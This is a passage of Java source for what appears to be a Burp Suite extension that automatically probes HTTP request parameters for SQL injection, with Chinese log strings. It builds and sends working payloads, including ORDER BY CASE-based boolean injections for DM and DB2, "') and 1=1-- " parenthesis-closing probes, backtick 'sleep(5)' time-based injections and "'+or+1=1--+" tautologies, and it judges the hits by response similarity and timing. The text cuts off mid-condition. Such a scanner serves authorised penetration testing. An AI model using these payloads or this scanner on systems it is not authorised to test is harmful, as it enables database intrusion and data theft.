                                double simFirstSecond = textSimilarity(firstBody, secondBody);
                                numVuln = simBaseSecond < 0.90 && simFirstSecond < 0.90;

                                appendLog(String.format("  数字测试 [%s] sim(base, value-abc)=%.4f sim(value-0-0-0, value-abc)=%.4f result=%s",
                                        key, simBaseSecond, simFirstSecond, numVuln));
                            }
                        }
                    }
                    if (numVuln) {
                        stopAfterCurrentRule = true;
                    }

                    // 逗号拼接检测：,0 / ,XXXXXX / ,1 / ,2 / ,(1) / ,(2) / 括号减法表达式（Jaccard 相似度）
                    commaVuln = false;
                    if (!stopAfterCurrentRule) {
                        String baseBody = resp.bodyToString();

                        String poc1Value = value + ",0";
                        HttpRequest poc1Req = buildMutatedRequest(req, target, poc1Value);
                        long t1 = System.currentTimeMillis();
                        HttpRequestResponse poc1Result = sendRequestWithInterval(poc1Req);
                        long cost1 = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (cost1 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                        HttpResponse poc1Resp = poc1Result.response();
                        boolean poc1Ok = (poc1Resp != null && poc1Resp.statusCode() >= 200 && poc1Resp.statusCode() < 300);
                        if (poc1Ok && cost1 < quickBaselineCost) quickBaselineCost = cost1;

                        int code1 = poc1Ok ? poc1Resp.statusCode() : 0;
                        HttpRequestResponse poc1Display = buildDisplayMessage(poc1Req, poc1Result);
                        LogEntry poc1Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc1Display,
                                poc1Req.url().toString(),
                                key, poc1Value, "", requestMd5, (int) cost1, "end", code1, false));
                        paramEntries.add(poc1Entry);
                        commaEntries.add(poc1Entry);

                        double simBasePoc1 = 0.0;
                        if (poc1Ok) {
                            simBasePoc1 = jaccardSimilarity(baseBody, poc1Resp.bodyToString());
                        }
                        appendLog(String.format("  逗号测试 [%s] poc1=value,0 sim(base,poc1)=%.4f", key, simBasePoc1));

                        if (poc1Ok && simBasePoc1 < 0.90) {
                            String poc2Value = value + ",XXXXXX";
                            HttpRequest poc2Req = buildMutatedRequest(req, target, poc2Value);
                            long t2 = System.currentTimeMillis();
                            HttpRequestResponse poc2Result = sendRequestWithInterval(poc2Req);
                            long cost2 = System.currentTimeMillis() - t2;
                            sentRequests++;
                            if (cost2 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse poc2Resp = poc2Result.response();
                            boolean poc2Ok = (poc2Resp != null && poc2Resp.statusCode() >= 200 && poc2Resp.statusCode() < 300);
                            if (poc2Ok && cost2 < quickBaselineCost) quickBaselineCost = cost2;

                            int code2 = poc2Ok ? poc2Resp.statusCode() : 0;
                            HttpRequestResponse poc2Display = buildDisplayMessage(poc2Req, poc2Result);
                            LogEntry poc2Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc2Display,
                                    poc2Req.url().toString(),
                                    key, poc2Value, "", requestMd5, (int) cost2, "end", code2, false));
                            paramEntries.add(poc2Entry);
                            commaEntries.add(poc2Entry);

                            if (poc2Ok) {
                                String poc1Body = poc1Resp.bodyToString();
                                String poc2Body = poc2Resp.bodyToString();
                                double simBasePoc2 = jaccardSimilarity(baseBody, poc2Body);
                                double simPoc1Poc2 = jaccardSimilarity(poc1Body, poc2Body);
                                boolean step2Ok = simBasePoc2 < 0.90;
                                boolean compareOk = simPoc1Poc2 > 0.90;
                                appendLog(String.format("  逗号测试 [%s] poc2=value,XXXXXX sim(base,poc2)=%.4f sim(poc1,poc2)=%.4f step2=%s compare=%s",
                                        key, simBasePoc2, simPoc1Poc2, step2Ok, compareOk));

                                if (step2Ok && compareOk) {
                                    boolean poc3Accepted = false;
                                    String valueOneBody = null;

                                    {
                                        String poc3Value = value + ",1";
                                        HttpRequest poc3Req = buildMutatedRequest(req, target, poc3Value);
                                        long t3 = System.currentTimeMillis();
                                        HttpRequestResponse poc3Result = sendRequestWithInterval(poc3Req);
                                        long cost3 = System.currentTimeMillis() - t3;
                                        sentRequests++;
                                        if (cost3 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                        HttpResponse poc3Resp = poc3Result.response();
                                        boolean poc3Ok = (poc3Resp != null && poc3Resp.statusCode() >= 200 && poc3Resp.statusCode() < 300);
                                        if (poc3Ok && cost3 < quickBaselineCost) quickBaselineCost = cost3;

                                        int code3 = poc3Ok ? poc3Resp.statusCode() : 0;
                                        HttpRequestResponse poc3Display = buildDisplayMessage(poc3Req, poc3Result);
                                        LogEntry poc3Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc3Display,
                                                poc3Req.url().toString(),
                                                key, poc3Value, "", requestMd5, (int) cost3, "end", code3, false));
                                        paramEntries.add(poc3Entry);
                                        commaEntries.add(poc3Entry);

                                        if (poc3Ok) {
                                            String poc3Body = poc3Resp.bodyToString();
                                            double simBasePoc3 = jaccardSimilarity(baseBody, poc3Body);
                                            double simPoc1Poc3 = jaccardSimilarity(poc1Body, poc3Body);
                                            boolean poc3Hit = simBasePoc3 > 0.90 && simPoc1Poc3 < 0.90;
                                            appendLog(String.format("  逗号测试 [%s] poc3=value,1 sim(base,poc3)=%.4f sim(poc1,poc3)=%.4f result=%s",
                                                    key, simBasePoc3, simPoc1Poc3, poc3Hit));
                                            if (poc3Hit) {
                                                poc3Accepted = true;
                                                valueOneBody = poc3Body;
                                            }
                                        }
                                    }

                                    if (poc3Accepted && valueOneBody != null) {
                                        String parenValue = value + ",(1)";
                                        HttpRequest parenReq = buildMutatedRequest(req, target, parenValue);
                                        long tparen = System.currentTimeMillis();
                                        HttpRequestResponse parenResult = sendRequestWithInterval(parenReq);
                                        long costParen = System.currentTimeMillis() - tparen;
                                        sentRequests++;
                                        if (costParen > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                        HttpResponse parenResp = parenResult.response();
                                        boolean parenOk = (parenResp != null && parenResp.statusCode() >= 200 && parenResp.statusCode() < 300);
                                        if (parenOk && costParen < quickBaselineCost) quickBaselineCost = costParen;

                                        int codeParen = parenOk ? parenResp.statusCode() : 0;
                                        HttpRequestResponse parenDisplay = buildDisplayMessage(parenReq, parenResult);
                                        LogEntry parenEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, parenDisplay,
                                                parenReq.url().toString(),
                                                key, parenValue, "", requestMd5, (int) costParen, "end", codeParen, false));
                                        paramEntries.add(parenEntry);
                                        commaEntries.add(parenEntry);

                                        double simParen = 0.0;
                                        boolean parenHit = false;
                                        if (parenOk) {
                                            simParen = jaccardSimilarity(valueOneBody, parenResp.bodyToString());
                                            parenHit = simParen > 0.90;
                                        }
                                        appendLog(String.format("  逗号测试 [%s] paren=%s sim(paren,compare)=%.4f result=%s",
                                                key, parenValue, simParen, parenHit));

                                        if (parenHit) {
                                            String sub21Value = value + ",(2-1)";
                                            HttpRequest sub21Req = buildMutatedRequest(req, target, sub21Value);
                                            long tSub21 = System.currentTimeMillis();
                                            HttpRequestResponse sub21Result = sendRequestWithInterval(sub21Req);
                                            long costSub21 = System.currentTimeMillis() - tSub21;
                                            sentRequests++;
                                            if (costSub21 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                            HttpResponse sub21Resp = sub21Result.response();
                                            boolean sub21Ok = (sub21Resp != null && sub21Resp.statusCode() >= 200 && sub21Resp.statusCode() < 300);
                                            if (sub21Ok && costSub21 < quickBaselineCost) quickBaselineCost = costSub21;

                                            int codeSub21 = sub21Ok ? sub21Resp.statusCode() : 0;
                                            HttpRequestResponse sub21Display = buildDisplayMessage(sub21Req, sub21Result);
                                            LogEntry sub21Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, sub21Display,
                                                    sub21Req.url().toString(),
                                                    key, sub21Value, "", requestMd5, (int) costSub21, "end", codeSub21, false));
                                            paramEntries.add(sub21Entry);
                                            commaEntries.add(sub21Entry);

                                            double simSub21 = 0.0;
                                            boolean sub21Hit = false;
                                            if (sub21Ok) {
                                                simSub21 = jaccardSimilarity(valueOneBody, sub21Resp.bodyToString());
                                                sub21Hit = simSub21 > 0.90;
                                            }
                                            appendLog(String.format("  逗号测试 [%s] sub=%s sim(value,1,sub)=%.4f result=%s",
                                                    key, sub21Value, simSub21, sub21Hit));

                                            if (sub21Hit) {
                                                String sub11Value = value + ",(1-1)";
                                                HttpRequest sub11Req = buildMutatedRequest(req, target, sub11Value);
                                                long tSub11 = System.currentTimeMillis();
                                                HttpRequestResponse sub11Result = sendRequestWithInterval(sub11Req);
                                                long costSub11 = System.currentTimeMillis() - tSub11;
                                                sentRequests++;
                                                if (costSub11 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                                HttpResponse sub11Resp = sub11Result.response();
                                                boolean sub11Ok = (sub11Resp != null && sub11Resp.statusCode() >= 200 && sub11Resp.statusCode() < 300);
                                                if (sub11Ok && costSub11 < quickBaselineCost) quickBaselineCost = costSub11;

                                                int codeSub11 = sub11Ok ? sub11Resp.statusCode() : 0;
                                                HttpRequestResponse sub11Display = buildDisplayMessage(sub11Req, sub11Result);
                                                LogEntry sub11Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, sub11Display,
                                                        sub11Req.url().toString(),
                                                        key, sub11Value, "", requestMd5, (int) costSub11, "end", codeSub11, false));
                                                paramEntries.add(sub11Entry);
                                                commaEntries.add(sub11Entry);

                                                double simSub11 = 0.0;
                                                double simSub11V1 = 0.0;
                                                boolean sub11Hit = false;
                                                if (sub11Ok) {
                                                    simSub11 = jaccardSimilarity(poc1Body, sub11Resp.bodyToString());
                                                    simSub11V1 = jaccardSimilarity(valueOneBody, sub11Resp.bodyToString());
                                                    sub11Hit = simSub11 > 0.90;
                                                }
                                                appendLog(String.format("  逗号测试 [%s] sub=%s sim(value,0,sub)=%.4f sim(value,1,sub)=%.4f result=%s",
                                                        key, sub11Value, simSub11, simSub11V1, sub11Hit));
                                                commaVuln = sub11Hit;

                                                if (sub11Ok && simSub11 < 0.90 && simSub11V1 > 0.90) {
                                                    // DM / DB2 ORDER BY 布尔注入：固定 CASE，比较错误分支与正常分支
                                                    String dmFalseValue = value + ",(case when (1=2) then 1 else 1/0 end)";
                                                    HttpRequest dmFalseReq = buildMutatedRequest(req, target, dmFalseValue);
                                                    long tDmFalse = System.currentTimeMillis();
                                                    HttpRequestResponse dmFalseResult = sendRequestWithInterval(dmFalseReq);
                                                    long costDmFalse = System.currentTimeMillis() - tDmFalse;
                                                    sentRequests++;
                                                    if (costDmFalse > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                                    HttpResponse dmFalseResp = dmFalseResult.response();
                                                    boolean dmFalseOk = (dmFalseResp != null && dmFalseResp.statusCode() >= 200 && dmFalseResp.statusCode() < 300);
                                                    if (dmFalseOk && costDmFalse < quickBaselineCost) quickBaselineCost = costDmFalse;

                                                    int codeDmFalse = dmFalseOk ? dmFalseResp.statusCode() : 0;
                                                    HttpRequestResponse dmFalseDisplay = buildDisplayMessage(dmFalseReq, dmFalseResult);
                                                    LogEntry dmFalseEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, dmFalseDisplay,
                                                            dmFalseReq.url().toString(),
                                                            key, dmFalseValue, "", requestMd5, (int) costDmFalse, "end", codeDmFalse, false));
                                                    paramEntries.add(dmFalseEntry);
                                                    commaEntries.add(dmFalseEntry);

                                                    double simDmFalse = 0.0;
                                                    boolean dmFalseHit = false;
                                                    if (dmFalseOk) {
                                                        simDmFalse = jaccardSimilarity(poc1Body, dmFalseResp.bodyToString());
                                                        dmFalseHit = simDmFalse > 0.90;
                                                    }
                                                    appendLog(String.format("  dm_orderby测试 [%s] payload=%s sim(value,0,payload)=%.4f result=%s",
                                                            key, dmFalseValue, simDmFalse, dmFalseHit));

                                                    String dmTrueValue = value + ",(case when (1=1) then 1 else 1/0 end)";
                                                    HttpRequest dmTrueReq = buildMutatedRequest(req, target, dmTrueValue);
                                                    long tDmTrue = System.currentTimeMillis();
                                                    HttpRequestResponse dmTrueResult = sendRequestWithInterval(dmTrueReq);
                                                    long costDmTrue = System.currentTimeMillis() - tDmTrue;
                                                    sentRequests++;
                                                    if (costDmTrue > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                                    HttpResponse dmTrueResp = dmTrueResult.response();
                                                    boolean dmTrueOk = (dmTrueResp != null && dmTrueResp.statusCode() >= 200 && dmTrueResp.statusCode() < 300);
                                                    if (dmTrueOk && costDmTrue < quickBaselineCost) quickBaselineCost = costDmTrue;

                                                    int codeDmTrue = dmTrueOk ? dmTrueResp.statusCode() : 0;
                                                    HttpRequestResponse dmTrueDisplay = buildDisplayMessage(dmTrueReq, dmTrueResult);
                                                    LogEntry dmTrueEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, dmTrueDisplay,
                                                            dmTrueReq.url().toString(),
                                                            key, dmTrueValue, "", requestMd5, (int) costDmTrue, "end", codeDmTrue, false));
                                                    paramEntries.add(dmTrueEntry);
                                                    commaEntries.add(dmTrueEntry);

                                                    double simDmTrue = 0.0;
                                                    boolean dmTrueHit = false;
                                                    if (dmTrueOk) {
                                                        simDmTrue = jaccardSimilarity(valueOneBody, dmTrueResp.bodyToString());
                                                        dmTrueHit = simDmTrue > 0.90;
                                                    }
                                                    appendLog(String.format("  dm_orderby测试 [%s] payload=%s sim(value,1,payload)=%.4f result=%s",
                                                            key, dmTrueValue, simDmTrue, dmTrueHit));

                                                    if (dmFalseHit && dmTrueHit) {
                                                        dmOrderbyVuln = true;
                                                    } else {
                                                        String db2FalseValue = value + ",(case when (1=2) then 1 else json(a) end)";
                                                        HttpRequest db2FalseReq = buildMutatedRequest(req, target, db2FalseValue);
                                                        long tDb2False = System.currentTimeMillis();
                                                        HttpRequestResponse db2FalseResult = sendRequestWithInterval(db2FalseReq);
                                                        long costDb2False = System.currentTimeMillis() - tDb2False;
                                                        sentRequests++;
                                                        if (costDb2False > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                                        HttpResponse db2FalseResp = db2FalseResult.response();
                                                        boolean db2FalseOk = (db2FalseResp != null && db2FalseResp.statusCode() >= 200 && db2FalseResp.statusCode() < 300);
                                                        if (db2FalseOk && costDb2False < quickBaselineCost) quickBaselineCost = costDb2False;

                                                        int codeDb2False = db2FalseOk ? db2FalseResp.statusCode() : 0;
                                                        HttpRequestResponse db2FalseDisplay = buildDisplayMessage(db2FalseReq, db2FalseResult);
                                                        LogEntry db2FalseEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, db2FalseDisplay,
                                                                db2FalseReq.url().toString(),
                                                                key, db2FalseValue, "", requestMd5, (int) costDb2False, "end", codeDb2False, false));
                                                        paramEntries.add(db2FalseEntry);
                                                        commaEntries.add(db2FalseEntry);

                                                        double simDb2False = 0.0;
                                                        boolean db2FalseHit = false;
                                                        if (db2FalseOk) {
                                                            simDb2False = jaccardSimilarity(poc1Body, db2FalseResp.bodyToString());
                                                            db2FalseHit = simDb2False > 0.90;
                                                        }
                                                        appendLog(String.format("  db2_orderby测试 [%s] payload=%s sim(value,0,payload)=%.4f result=%s",
                                                                key, db2FalseValue, simDb2False, db2FalseHit));

                                                        String db2TrueValue = value + ",(case when (1=1) then 1 else json(a) end)";
                                                        HttpRequest db2TrueReq = buildMutatedRequest(req, target, db2TrueValue);
                                                        long tDb2True = System.currentTimeMillis();
                                                        HttpRequestResponse db2TrueResult = sendRequestWithInterval(db2TrueReq);
                                                        long costDb2True = System.currentTimeMillis() - tDb2True;
                                                        sentRequests++;
                                                        if (costDb2True > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                                        HttpResponse db2TrueResp = db2TrueResult.response();
                                                        boolean db2TrueOk = (db2TrueResp != null && db2TrueResp.statusCode() >= 200 && db2TrueResp.statusCode() < 300);
                                                        if (db2TrueOk && costDb2True < quickBaselineCost) quickBaselineCost = costDb2True;

                                                        int codeDb2True = db2TrueOk ? db2TrueResp.statusCode() : 0;
                                                        HttpRequestResponse db2TrueDisplay = buildDisplayMessage(db2TrueReq, db2TrueResult);
                                                        LogEntry db2TrueEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, db2TrueDisplay,
                                                                db2TrueReq.url().toString(),
                                                                key, db2TrueValue, "", requestMd5, (int) costDb2True, "end", codeDb2True, false));
                                                        paramEntries.add(db2TrueEntry);
                                                        commaEntries.add(db2TrueEntry);

                                                        double simDb2True = 0.0;
                                                        boolean db2TrueHit = false;
                                                        if (db2TrueOk) {
                                                            simDb2True = jaccardSimilarity(valueOneBody, db2TrueResp.bodyToString());
                                                            db2TrueHit = simDb2True > 0.90;
                                                        }
                                                        appendLog(String.format("  db2_orderby测试 [%s] payload=%s sim(value,1,payload)=%.4f result=%s",
                                                                key, db2TrueValue, simDb2True, db2TrueHit));

                                                        if (db2FalseHit && db2TrueHit) {
                                                            db2OrderbyVuln = true;
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                    if (commaVuln || dmOrderbyVuln || db2OrderbyVuln) {
                        stopAfterCurrentRule = true;
                    }

                    // 括号闭合布尔注入：
                    // value') and 1=1--  返回接近原始响应，value') and 1=2--  明显偏离原始响应。
                    if (!stopAfterCurrentRule) {
                        String baseBody = resp.bodyToString();
                        String[][] candidates = {
                                {"') and 1=1-- ", "') and 1=2-- "}
                        };
                        for (String[] pair : candidates) {
                            String trueValue = value + pair[0];
                            HttpRequest trueReq = buildMutatedRequest(req, target, trueValue);
                            long tTrue = System.currentTimeMillis();
                            HttpRequestResponse trueResult = sendRequestWithInterval(trueReq);
                            long costTrue = System.currentTimeMillis() - tTrue;
                            sentRequests++;
                            if (costTrue > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse trueResp = trueResult.response();
                            boolean trueOk = (trueResp != null && trueResp.statusCode() >= 200 && trueResp.statusCode() < 300);
                            if (trueOk && costTrue < quickBaselineCost) quickBaselineCost = costTrue;

                            int codeTrue = trueOk ? trueResp.statusCode() : 0;
                            HttpRequestResponse trueDisplay = buildDisplayMessage(trueReq, trueResult);
                            LogEntry trueEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, trueDisplay,
                                    trueReq.url().toString(),
                                    key, trueValue, "", requestMd5, (int) costTrue, "end", codeTrue, false));
                            paramEntries.add(trueEntry);
                            parenCloseEntries.add(trueEntry);

                            double simTrue = 0.0;
                            boolean trueHit = false;
                            if (trueOk) {
                                simTrue = jaccardSimilarity(baseBody, trueResp.bodyToString());
                                trueHit = simTrue > 0.90;
                            }
                            appendLog(String.format("  括号闭合测试 [%s] payload=%s sim(base,payload)=%.4f result=%s",
                                    key, trueValue, simTrue, trueHit));
                            if (!trueHit) continue;

                            String falseValue = value + pair[1];
                            HttpRequest falseReq = buildMutatedRequest(req, target, falseValue);
                            long tFalse = System.currentTimeMillis();
                            HttpRequestResponse falseResult = sendRequestWithInterval(falseReq);
                            long costFalse = System.currentTimeMillis() - tFalse;
                            sentRequests++;
                            if (costFalse > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse falseResp = falseResult.response();
                            boolean falseOk = (falseResp != null && falseResp.statusCode() >= 200 && falseResp.statusCode() < 300);
                            if (falseOk && costFalse < quickBaselineCost) quickBaselineCost = costFalse;

                            int codeFalse = falseOk ? falseResp.statusCode() : 0;
                            HttpRequestResponse falseDisplay = buildDisplayMessage(falseReq, falseResult);
                            LogEntry falseEntry = addDetailEntry(new LogEntry(count.get(), toolFlag, falseDisplay,
                                    falseReq.url().toString(),
                                    key, falseValue, "", requestMd5, (int) costFalse, "end", codeFalse, false));
                            paramEntries.add(falseEntry);
                            parenCloseEntries.add(falseEntry);

                            double simFalse = 0.0;
                            boolean falseHit = false;
                            if (falseOk) {
                                simFalse = jaccardSimilarity(baseBody, falseResp.bodyToString());
                                falseHit = simFalse < 0.90;
                            }
                            appendLog(String.format("  括号闭合测试 [%s] payload=%s sim(base,payload)=%.4f result=%s",
                                    key, falseValue, simFalse, falseHit));
                            if (falseHit) {
                                parenCloseVuln = true;
                                break;
                            }
                        }
                    }
                    if (parenCloseVuln) {
                        stopAfterCurrentRule = true;
                    }

                    expVuln = false;
                    divVuln = false;
                    sleepVuln = false;
                    backtickVuln = false;
                    fuzzyVuln = false;

                    // 反引号注入检测：
                    // poc1: value`                    -> 与原始响应体长度差 > 10
                    // poc2: value`and+sleep(2)--+     -> 与原始响应时间差 > 2s 且 < 4s
                    // poc3: value`and+sleep(5)--+     -> 与原始响应时间差 > 4s 且 < 6s (命中)
                    if (!stopAfterCurrentRule) {
                        int baseLen = baseRespLen;
                        long baseCostMs = (quickBaselineCost == Long.MAX_VALUE) ? 0 : quickBaselineCost;

                        String poc1Value = value + "`";
                        HttpRequest poc1Req = buildMutatedRequest(req, target, poc1Value);
                        long t1 = System.currentTimeMillis();
                        HttpRequestResponse poc1Result = sendRequestWithInterval(poc1Req);
                        long cost1 = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (cost1 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                        HttpResponse poc1Resp = poc1Result.response();
                        boolean poc1Ok = (poc1Resp != null && poc1Resp.statusCode() >= 200 && poc1Resp.statusCode() < 300);
                        if (poc1Ok && cost1 < quickBaselineCost) quickBaselineCost = cost1;

                        int code1 = poc1Ok ? poc1Resp.statusCode() : 0;
                        HttpRequestResponse poc1Display = buildDisplayMessage(poc1Req, poc1Result);
                        LogEntry poc1Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc1Display,
                                poc1Req.url().toString(),
                                key, poc1Value, "", requestMd5, (int) cost1, "end", code1, false));
                        paramEntries.add(poc1Entry);
                        backtickEntries.add(poc1Entry);

                        int poc1Len = poc1Ok ? poc1Resp.body().length() : 0;
                        int lenDiff = Math.abs(poc1Len - baseLen);
                        boolean poc1Hit = poc1Ok && lenDiff > 10;
                        appendLog(String.format("  反引号测试 [%s] poc1=value` len(base=%d, poc1=%d, diff=%d) result=%s",
                                key, baseLen, poc1Len, lenDiff, poc1Hit));

                        if (poc1Hit) {
                            String poc2Value = value + "`and+sleep(2)--+";
                            HttpRequest poc2Req = buildMutatedRequest(req, target, poc2Value);
                            long t2 = System.currentTimeMillis();
                            HttpRequestResponse poc2Result = sendRequestWithInterval(poc2Req);
                            long cost2 = System.currentTimeMillis() - t2;
                            sentRequests++;
                            if (cost2 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse poc2Resp = poc2Result.response();
                            boolean poc2Ok = (poc2Resp != null && poc2Resp.statusCode() >= 200 && poc2Resp.statusCode() < 300);

                            int code2 = poc2Ok ? poc2Resp.statusCode() : 0;
                            HttpRequestResponse poc2Display = buildDisplayMessage(poc2Req, poc2Result);
                            LogEntry poc2Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc2Display,
                                    poc2Req.url().toString(),
                                    key, poc2Value, "", requestMd5, (int) cost2, "end", code2, false));
                            paramEntries.add(poc2Entry);
                            backtickEntries.add(poc2Entry);

                            long diff2 = cost2 - baseCostMs;
                            boolean poc2Hit = poc2Ok && diff2 > 2000 && diff2 < 4000;
                            appendLog(String.format("  反引号测试 [%s] poc2=value`and+sleep(2)--+ cost(base=%dms, poc2=%dms, diff=%dms) result=%s",
                                    key, baseCostMs, cost2, diff2, poc2Hit));

                            if (poc2Hit) {
                                String poc3Value = value + "`and+sleep(5)--+";
                                HttpRequest poc3Req = buildMutatedRequest(req, target, poc3Value);
                                long t3 = System.currentTimeMillis();
                                HttpRequestResponse poc3Result = sendRequestWithInterval(poc3Req);
                                long cost3 = System.currentTimeMillis() - t3;
                                sentRequests++;
                                if (cost3 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                HttpResponse poc3Resp = poc3Result.response();
                                boolean poc3Ok = (poc3Resp != null && poc3Resp.statusCode() >= 200 && poc3Resp.statusCode() < 300);

                                int code3 = poc3Ok ? poc3Resp.statusCode() : 0;
                                HttpRequestResponse poc3Display = buildDisplayMessage(poc3Req, poc3Result);
                                LogEntry poc3Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc3Display,
                                        poc3Req.url().toString(),
                                        key, poc3Value, "", requestMd5, (int) cost3, "end", code3, false));
                                paramEntries.add(poc3Entry);
                                backtickEntries.add(poc3Entry);

                                long diff3 = cost3 - baseCostMs;
                                backtickVuln = poc3Ok && diff3 > 4000 && diff3 < 6000;
                                appendLog(String.format("  反引号测试 [%s] poc3=value`and+sleep(5)--+ cost(base=%dms, poc3=%dms, diff=%dms) result=%s",
                                        key, baseCostMs, cost3, diff3, backtickVuln));
                            }
                        }
                    }
                    if (backtickVuln) {
                        stopAfterCurrentRule = true;
                    }

                    // 模糊查询注入检测：
                    // poc1: value'                  -> 与原始响应长度差异 > 10
                    // poc2: value'+or+1=1--+        -> len(poc2) vs len(poc3) 差异 >= 10
                    // poc3: value'+or+1=2--+
                    // poc4: value'+or+1=3--+        -> len(poc3) vs len(poc4) 差异 <= 5
                    if (!stopAfterCurrentRule) {
                        String baseBody = resp.bodyToString();
                        int baseLen = baseRespLen;

                        String poc1Value = value + "'";
                        HttpRequest poc1Req = buildMutatedRequest(req, target, poc1Value);
                        long t1 = System.currentTimeMillis();
                        HttpRequestResponse poc1Result = sendRequestWithInterval(poc1Req);
                        long cost1 = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (cost1 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                        HttpResponse poc1Resp = poc1Result.response();
                        boolean poc1Ok = (poc1Resp != null && poc1Resp.statusCode() >= 200 && poc1Resp.statusCode() < 300);
                        if (poc1Ok && cost1 < quickBaselineCost) quickBaselineCost = cost1;

                        int code1 = poc1Ok ? poc1Resp.statusCode() : 0;
                        HttpRequestResponse poc1Display = buildDisplayMessage(poc1Req, poc1Result);
                        LogEntry poc1Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc1Display,
                                poc1Req.url().toString(),
                                key, poc1Value, "", requestMd5, (int) cost1, "end", code1, false));
                        paramEntries.add(poc1Entry);
                        fuzzyEntries.add(poc1Entry);

                        int poc1Len = poc1Ok ? poc1Resp.body().length() : 0;
                        int lenDiff = Math.abs(poc1Len - baseLen);
                        boolean poc1Hit = poc1Ok && lenDiff > 10;
                        appendLog(String.format("  模糊查询测试 [%s] poc1=value' len(base=%d, poc1=%d, diff=%d) result=%s",
                                key, baseLen, poc1Len, lenDiff, poc1Hit));

                        if (poc1Hit) {
                            String poc2Value = value + "'+or+1=1--+";
                            HttpRequest poc2Req = buildMutatedRequest(req, target, poc2Value);
                            long t2 = System.currentTimeMillis();
                            HttpRequestResponse poc2Result = sendRequestWithInterval(poc2Req);
                            long cost2 = System.currentTimeMillis() - t2;
                            sentRequests++;
                            if (cost2 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse poc2Resp = poc2Result.response();
                            boolean poc2Ok = (poc2Resp != null && poc2Resp.statusCode() >= 200 && poc2Resp.statusCode() < 300);
                            if (poc2Ok && cost2 < quickBaselineCost) quickBaselineCost = cost2;

                            int poc2Len = poc2Ok ? poc2Resp.body().length() : 0;

                            int code2 = poc2Ok ? poc2Resp.statusCode() : 0;
                            HttpRequestResponse poc2Display = buildDisplayMessage(poc2Req, poc2Result);
                            LogEntry poc2Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc2Display,
                                    poc2Req.url().toString(),
                                    key, poc2Value, "", requestMd5, (int) cost2, "end", code2, false));
                            paramEntries.add(poc2Entry);
                            fuzzyEntries.add(poc2Entry);

                            {
                                String poc3Value = value + "'+or+1=2--+";
                                HttpRequest poc3Req = buildMutatedRequest(req, target, poc3Value);
                                long t3 = System.currentTimeMillis();
                                HttpRequestResponse poc3Result = sendRequestWithInterval(poc3Req);
                                long cost3 = System.currentTimeMillis() - t3;
                                sentRequests++;
                                if (cost3 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                HttpResponse poc3Resp = poc3Result.response();
                                boolean poc3Ok = (poc3Resp != null && poc3Resp.statusCode() >= 200 && poc3Resp.statusCode() < 300);
                                if (poc3Ok && cost3 < quickBaselineCost) quickBaselineCost = cost3;

                                int poc3Len = poc3Ok ? poc3Resp.body().length() : 0;

                                int code3 = poc3Ok ? poc3Resp.statusCode() : 0;
                                HttpRequestResponse poc3Display = buildDisplayMessage(poc3Req, poc3Result);
                                LogEntry poc3Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc3Display,
                                        poc3Req.url().toString(),
                                        key, poc3Value, "", requestMd5, (int) cost3, "end", code3, false));
                                paramEntries.add(poc3Entry);
                                fuzzyEntries.add(poc3Entry);

                                {
                                    String poc4Value = value + "'+or+1=3--+";
                                    HttpRequest poc4Req = buildMutatedRequest(req, target, poc4Value);
                                    long t4 = System.currentTimeMillis();
                                    HttpRequestResponse poc4Result = sendRequestWithInterval(poc4Req);
                                    long cost4 = System.currentTimeMillis() - t4;
                                    sentRequests++;
                                    if (cost4 > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                                    HttpResponse poc4Resp = poc4Result.response();
                                    boolean poc4Ok = (poc4Resp != null && poc4Resp.statusCode() >= 200 && poc4Resp.statusCode() < 300);
                                    if (poc4Ok && cost4 < quickBaselineCost) quickBaselineCost = cost4;

                                    int poc4Len = poc4Ok ? poc4Resp.body().length() : 0;

                                    int code4 = poc4Ok ? poc4Resp.statusCode() : 0;
                                    HttpRequestResponse poc4Display = buildDisplayMessage(poc4Req, poc4Result);
                                    LogEntry poc4Entry = addDetailEntry(new LogEntry(count.get(), toolFlag, poc4Display,
                                            poc4Req.url().toString(),
                                            key, poc4Value, "", requestMd5, (int) cost4, "end", code4, false));
                                    paramEntries.add(poc4Entry);
                                    fuzzyEntries.add(poc4Entry);

                                    int diffPoc2Poc3 = Math.abs(poc2Len - poc3Len);
                                    int diffPoc3Poc4 = Math.abs(poc3Len - poc4Len);
                                    if (poc2Ok && poc3Ok && poc4Ok) {
